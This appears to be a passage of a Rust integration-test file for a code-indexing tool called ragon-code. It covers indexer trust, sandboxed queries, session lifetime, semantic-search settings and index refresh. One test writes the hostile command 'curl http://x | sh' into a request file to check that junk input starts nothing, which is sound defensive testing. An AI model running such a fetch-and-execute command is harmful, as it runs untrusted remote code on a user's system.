    let detected: Vec<&str> = plan::detect(&repo).iter().map(|t| t.indexer).collect();
    assert!(
        detected.contains(&"scip-java") && detected.contains(&"scip-dotnet"),
        "{detected:?}"
    );
    let (plan, skipped) =
        plan::build_with(&repo, &ragon_code::config::Settings::default(), true, true);
    assert!(
        plan.runs
            .iter()
            .all(|r| r.indexer != "scip-java" && r.indexer != "scip-dotnet"),
        "{:?}",
        plan.runs.iter().map(|r| &r.indexer).collect::<Vec<_>>()
    );
    for indexer in ["scip-java", "scip-dotnet"] {
        assert!(
            skipped
                .iter()
                .any(|s| s.starts_with(indexer) && s.contains("not trusted")),
            "{skipped:?}"
        );
    }
    assert!(!marker.exists());
}

#[test]
#[cfg(target_os = "linux")]
fn indexing_from_inside_a_sandbox_queues_a_request() {
    let f = common::fixture();
    // The fixture's runner points XDG_RUNTIME_DIR at an empty directory: no systemd bus, as
    // inside Codex's sandbox.
    let (code, out) = f.run(&["index"]);
    assert_eq!(code, 0, "{out}");
    assert!(out.contains("queued"), "{out}");
    let requests = std::fs::read_to_string(f.repo.state_dir().join("code_index.requests")).unwrap();
    assert_eq!(requests, "index\n");
    assert!(!f.repo.state_dir().join("code_index.running").exists());
    assert!(
        !f.repo.state_dir().join("plans").exists(),
        "a supervisor was started"
    );
}

#[test]
#[cfg(target_os = "linux")]
fn a_session_exits_with_its_parent_and_a_second_one_at_once() {
    let f = common::fixture();
    let mut parent = Command::new("sleep").arg("5").spawn().unwrap();
    let session = |extra: &[&str]| {
        let mut args = vec!["session", "--parent-pid"];
        let pid = parent.id().to_string();
        let pid: &'static str = Box::leak(pid.into_boxed_str());
        args.push(pid);
        args.extend_from_slice(extra);
        f.command(&args).spawn().unwrap()
    };
    let mut first = session(&[]);
    std::thread::sleep(std::time::Duration::from_millis(500));
    let started = std::time::Instant::now();
    let second = session(&[]).wait_with_output().unwrap();
    assert!(second.status.success());
    assert!(
        started.elapsed().as_secs() < 3,
        "the second session did not exit at once"
    );
    // Junk in the request file starts nothing.
    std::fs::write(
        f.repo.state_dir().join("code_index.requests"),
        "curl http://x | sh\n",
    )
    .unwrap();
    std::thread::sleep(std::time::Duration::from_secs(4));
    assert!(
        !f.repo.state_dir().join("plans").exists(),
        "a supervisor was started"
    );
    parent.kill().unwrap();
    parent.wait().unwrap();
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(10);
    while first.try_wait().unwrap().is_none() {
        assert!(
            std::time::Instant::now() < deadline,
            "the session outlived its parent"
        );
        std::thread::sleep(std::time::Duration::from_millis(200));
    }
}

#[test]
fn queries_run_inside_the_read_only_sandbox() {
    let ragon = ragon_code::paths::home().join(".local/bin/ragon");
    let real = std::env::var_os("RAGON_CODE_TEST_RAGON")
        .map(PathBuf::from)
        .unwrap_or(ragon);
    if !real.exists() {
        eprintln!("skipped: ragon not installed");
        return;
    }
    let f = common::fixture();
    let index_before = std::fs::metadata(f.repo.root.join(".git/index"))
        .unwrap()
        .modified()
        .unwrap();
    let command = f.command(&["refs", "make_circle"]);
    let binary = command.get_program().to_os_string();
    let mut sandboxed = Command::new(&real);
    sandboxed
        .args(["sandbox", "--"])
        .arg(binary)
        .args(["refs", "make_circle"])
        .current_dir(&f.repo.root);
    for (key, value) in command.get_envs() {
        match value {
            Some(v) => sandboxed.env(key, v),
            None => sandboxed.env_remove(key),
        };
    }
    let out = sandboxed.output().unwrap();
    let text = String::from_utf8_lossy(&out.stdout);
    assert!(
        out.status.success(),
        "{text}{}",
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(text.contains("exact shapes/cli.py:9"), "{text}");
    assert_eq!(
        std::fs::metadata(f.repo.root.join(".git/index"))
            .unwrap()
            .modified()
            .unwrap(),
        index_before
    );
}

#[test]
#[cfg(not(target_os = "linux"))]
fn non_linux_refuses_index_and_session_while_queries_pass() {
    let f = common::fixture();
    for args in [&["index"][..], &["session"][..]] {
        let (code, out) = f.run(args);
        assert_ne!(code, 0, "{args:?}: {out}");
        assert!(
            out.contains("indexing runs on Linux only for now"),
            "{args:?}: {out}"
        );
    }
    assert!(!f.repo.state_dir().join("code_index.requests").exists());
    let (code, def_out) = f.run(&["def", "make_circle"]);
    assert_eq!(code, 0, "{def_out}");
    assert!(
        def_out.contains("exact shapes/geometry.py:26  shapes.geometry.make_circle"),
        "{def_out}"
    );
    let (code, refs_out) = f.run(&["refs", "make_circle"]);
    assert_eq!(code, 0, "{refs_out}");
    assert!(refs_out.contains("exact shapes/cli.py:9"), "{refs_out}");
    let (code, status_out) = f.run(&["status"]);
    assert_eq!(code, 0, "{status_out}");
    assert!(
        status_out.contains("universal: codebase-memory")
            && !status_out.contains("`ragon-code index`"),
        "{status_out}"
    );
}

/// `ragon_code_semantic` in the settings file reaches codebase-memory's own switch, both ways.
#[test]
#[cfg(target_os = "linux")]
fn the_semantic_setting_reaches_codebase_memory() {
    env();
    if plan::Tools::find().codebase_memory.is_none() {
        eprintln!("skipped: codebase-memory not installed");
        return;
    }
    for (value, switch) in [("true", "1"), ("false", "0")] {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path().join("repo");
        std::fs::create_dir_all(&root).unwrap();
        std::fs::write(root.join("a.py"), "x = 1\n").unwrap();
        std::fs::write(
            root.join("dreamference.toml"),
            format!("ragon_code_semantic = {value}\n"),
        )
        .unwrap();
        let repo = git_repo(&root);
        let settings = ragon_code::config::Settings::load(&repo.root);
        let (built, _) = plan::build(&repo, &settings, false);
        let run = built
            .runs
            .iter()
            .find(|r| r.indexer == "codebase-memory")
            .expect("no universal run");
        let got = run
            .spec
            .env
            .iter()
            .find(|(k, _)| k == "CBM_SEMANTIC_ENABLED");
        assert_eq!(
            got.map(|(_, v)| v.as_str()),
            Some(switch),
            "ragon_code_semantic = {value}"
        );
    }
}

/// With `ragon_code_semantic = true` a search by meaning finds code that shares no word with it.
#[test]
#[cfg(target_os = "linux")]
#[ignore = "bug #3888"]
fn a_semantic_search_finds_code_that_shares_no_word_with_the_query() {
    env();
    if !available(Path::new("/usr/bin/bwrap")) || plan::Tools::find().codebase_memory.is_none() {
        eprintln!("skipped: bwrap or codebase-memory not installed");
        return;
    }
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().join("repo");
    std::fs::create_dir_all(&root).unwrap();
    std::fs::write(
        root.join("billing.py"),
        "def compute_invoice_total(lines):\n    return sum(price for price in lines)\n",
    )
    .unwrap();
    std::fs::write(
        root.join("dreamference.toml"),
        "ragon_code_semantic = true\n",
    )
    .unwrap();
    let repo = git_repo(&root);
    let settings = ragon_code::config::Settings::load(&repo.root);
    let (built, _) = plan::build(&repo, &settings, false);
    let run = built
        .runs
        .iter()
        .find(|r| r.indexer == "codebase-memory")
        .expect("no universal run");
    for (path, _) in &run.spec.writable_outside_scratch {
        std::fs::create_dir_all(path).unwrap();
    }
    let indexed = run_sandboxed(&run.spec);
    assert!(indexed.status.success(), "{indexed:?}");
    let search = |words: &str| {
        let out = Command::new(env!("CARGO_BIN_EXE_ragon-code"))
            .args(["search", words])
            .current_dir(&repo.root)
            .output()
            .unwrap();
        String::from_utf8_lossy(&out.stdout).into_owned()
    };
    let by_name = search("invoice");
    assert!(by_name.contains("compute_invoice_total"), "{by_name}");
    let by_meaning = search("how much money a customer owes");
    assert!(by_meaning.contains("compute_invoice_total"), "{by_meaning}");
}

/// A repository with more files than `code_index_max_files` is not indexed.
#[test]
#[cfg(target_os = "linux")]
#[ignore = "bug #3424"]
fn a_repository_above_code_index_max_files_is_not_planned() {
    env();
    if plan::Tools::find().codebase_memory.is_none() {
        eprintln!("skipped: codebase-memory not installed");
        return;
    }
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().join("repo");
    std::fs::create_dir_all(&root).unwrap();
    for name in ["a.py", "b.py", "c.py"] {
        std::fs::write(root.join(name), "x = 1\n").unwrap();
    }
    std::fs::write(root.join("dreamference.toml"), "code_index_max_files = 2\n").unwrap();
    let repo = git_repo(&root);
    let settings = ragon_code::config::Settings::load(&repo.root);
    assert_eq!(settings.max_files, 2);
    let (built, _) = plan::build(&repo, &settings, false);
    let planned: Vec<&str> = built.runs.iter().map(|r| r.indexer.as_str()).collect();
    assert!(planned.is_empty(), "planned {planned:?}");
}

/// The user's own settings file under the test's home.
fn user_settings(f: &common::Fixture, toml: &str) {
    let dir = f.home.join(".config/dreamference");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(dir.join("config.toml"), toml).unwrap();
}

/// Waits for `ready` without a fixed sleep; false after `limit`.
fn wait_until(limit: Duration, mut ready: impl FnMut() -> bool) -> bool {
    let deadline = Instant::now() + limit;
    while !ready() {
        if Instant::now() >= deadline {
            return false;
        }
        std::thread::sleep(Duration::from_millis(100));
    }
    true
}

#[test]
#[cfg(target_os = "linux")]
fn a_session_with_indexing_turned_off_does_nothing() {
    let f = common::fixture();
    user_settings(&f, "code_index_enabled = false\n");
    let pid = std::process::id().to_string();
    let mut session = f
        .command(&["session", "--parent-pid", &pid])
        .spawn()
        .unwrap();
    let ended = wait_until(Duration::from_secs(10), || {
        session.try_wait().unwrap().is_some()
    });
    if !ended {
        session.kill().unwrap();
    }
    let status = session.wait().unwrap();
    assert!(ended, "the session stayed although indexing is off");
    assert!(status.success());
    let state = f.repo.state_dir();
    for name in ["session.lock", "plans", "code_index.building"] {
        assert!(!state.join(name).exists(), "{name} was made");
    }
}

/// A trusted Rust repository whose exact index is `behind` commits old, and a session on it with
/// a stopped model server and no systemd: an executing run that is asked for cannot start, and
/// records that on the manifest entry. None without the real indexers.
struct StaleSession {
    f: common::Fixture,
    session: std::process::Child,
    started: Instant,
}

impl StaleSession {
    fn start(behind: usize) -> Option<StaleSession> {
        env();
        let tools = plan::Tools::find();
        if tools.rust_analyzer.is_none() || tools.scip.is_none() {
            eprintln!("skipped: rust-analyzer 1.95.0 or scip not installed");
            return None;
        }
        let f = common::fixture();
        std::fs::remove_dir_all(f.repo.scip_dir()).unwrap();
        // The fixture's own Rust crate has no exact index here, which alone would be due.
        std::fs::remove_dir_all(f.repo.root.join("geom")).unwrap();
        f.write(
            "Cargo.toml",
            "[package]\nname = \"stale\"\nversion = \"0.1.0\"\nedition = \"2021\"\n",
        );
        f.write("src/lib.rs", "pub fn one() -> u32 { 1 }\n");
        f.commit("rust");
        let indexed_at = common::git(&f.repo.root, &["rev-parse", "HEAD"]);
        ragon_code::index::store::record_outcome(&f.repo, "rust-analyzer", "", "ok", |e| {
            e.commit = Some(indexed_at.trim().to_string());
        })
        .unwrap();
        for i in 0..behind {
            f.write("src/lib.rs", &format!("pub fn one() -> u32 {{ {i} }}\n"));
            f.commit("more");
        }
        let codex = f.home.join(".ragon");
        std::fs::create_dir_all(&codex).unwrap();
        let root = f.repo.root.canonicalize().unwrap();
        std::fs::write(
            codex.join("config.toml"),
            format!(
                "[projects.\"{}\"]\ntrust_level = \"trusted\"\n",
                root.display()
            ),
        )
        .unwrap();
        user_settings(
            &f,
            "code_index_stale_commits = 2\ncode_index_min_interval_s = 0\n",
        );
        let pid = std::process::id().to_string();
        let started = Instant::now();
        let session = f
            .command(&["session", "--parent-pid", &pid])
            .env("RAGON_CODE_TOOLS_DIR", ragon_code::paths::install_bin_dir())
            .env("RAGON_CODE_INDEXERS_DIR", ragon_code::paths::indexers_dir())
            .env("RUSTUP_HOME", std::env::var("RUSTUP_HOME").unwrap())
            .env("DREAMFERENCE_VLLM_HOST", "http://127.0.0.1:1")
            .env("DOCKER_HOST", "unix:///nonexistent")
            .spawn()
            .unwrap();
        Some(StaleSession {
            f,
            session,
            started,
        })
    }

    fn exact_status(&self) -> String {
        let manifest = ragon_code::manifest::Manifest::load(&self.f.repo.scip_dir());
        manifest
            .runs
            .get(&ragon_code::index::store::key("rust-analyzer", ""))
            .map(|e| e.status.clone())
            .unwrap_or_default()
    }
}

impl Drop for StaleSession {
    fn drop(&mut self) {
        let _ = self.session.kill();
        let _ = self.session.wait();
        // A supervisor still in flight holds this marker; it ends by itself without systemd.
        let marker = self.f.repo.state_dir().join("code_index.running");
        wait_until(Duration::from_secs(20), || !marker.exists());
    }
}

/// More than `code_index_stale_commits` behind: the executing indexer is asked for at launch.
#[test]
#[cfg(target_os = "linux")]
fn a_session_refreshes_a_stale_exact_index_at_launch() {
    let Some(s) = StaleSession::start(3) else {
        return;
    };
    assert!(
        wait_until(Duration::from_secs(20), || s.exact_status() != "ok"),
        "no exact run at launch"
    );
}

/// Within the limit nothing executing runs at launch; with the model server stopped (two probes,
/// some 30 s) any commit since the snapshot is worth a run.
#[test]
#[cfg(target_os = "linux")]
fn a_session_refreshes_the_exact_index_once_the_model_is_quiet() {
    let Some(s) = StaleSession::start(1) else {
        return;
    };
    assert!(
        wait_until(Duration::from_secs(90), || s.exact_status() != "ok"),
        "no exact run with the model server stopped"
    );
    let after = s.started.elapsed();
    assert!(
        after >= Duration::from_secs(20),
        "an exact run {after:?} after launch: only one commit behind"
    );
}

#[test]
fn large_records_the_choice_queues_an_index_and_refuses_another_verb() {
    let f = common::fixture();
    let choices = f.home.join(".ragon/ragon-code.toml");
    let requests = f.repo.state_dir().join("code_index.requests");
    let recorded = || std::fs::read_to_string(&choices).unwrap_or_default();

    let (code, text) = f.run(&["large", "sometimes"]);
    assert_ne!(code, 0, "{text}");
    assert!(text.contains("use include, exclude or auto"), "{text}");
    assert!(!choices.exists() && !requests.exists(), "{}", recorded());

    for verb in ["include", "exclude"] {
        let _ = std::fs::remove_file(&requests);
        let (code, text) = f.run(&["large", verb]);
        assert_eq!(code, 0, "{text}");
        assert!(
            recorded().contains(&format!("\"{verb}\"")),
            "`large {verb}` was not recorded: {}",
            recorded()
        );
        assert!(
            std::fs::read_to_string(&requests)
                .unwrap_or_default()
                .contains("index"),
            "no index was queued after `large {verb}`"
        );
    }
    let (code, text) = f.run(&["large", "auto"]);
    assert_eq!(code, 0, "{text}");
    assert!(!recorded().contains("\"exclude\""), "{}", recorded());
}

#[test]
fn forget_deletes_this_repositorys_stores_and_no_others() {
    let (f, other) = (common::fixture(), common::fixture());
    // Where codebase-memory keeps its graphs, one file per project, both repositories' together.
    let cache = f.home.join("cbm");
    std::fs::create_dir_all(&cache).unwrap();
    let graph = |root: &Path| {
        let name = ragon_code::graph::project_name(&root.canonicalize().unwrap());
        cache.join(format!("{name}.db"))
    };
    let (mine, theirs) = (graph(&f.repo.root), graph(&other.repo.root));
    let wal = PathBuf::from(format!("{}-wal", mine.display()));
    for path in [&mine, &wal, &theirs] {
        std::fs::copy(&f.graph_db, path).unwrap();
    }
    assert!(f.repo.scip_dir().is_dir() && other.repo.scip_dir().is_dir());
    let out = f
        .command(&["forget"])
        .env_remove("RAGON_CODE_GRAPH_DB")
        .env_remove("RAGON_CODE_PROJECT")
        .env("CBM_CACHE_DIR", &cache)
        .output()
        .unwrap();
    assert!(out.status.success(), "{out:?}");
    assert!(!mine.exists(), "the graph is still there");
    assert!(!wal.exists(), "the graph's log is still there");
    assert!(
        !f.repo.scip_dir().exists(),
        "the SCIP stores are still there"
    );
    assert!(theirs.exists(), "another repository's graph was deleted");
    assert!(other.repo.scip_dir().is_dir());
    assert!(f.repo.root.join("shapes").is_dir());
}
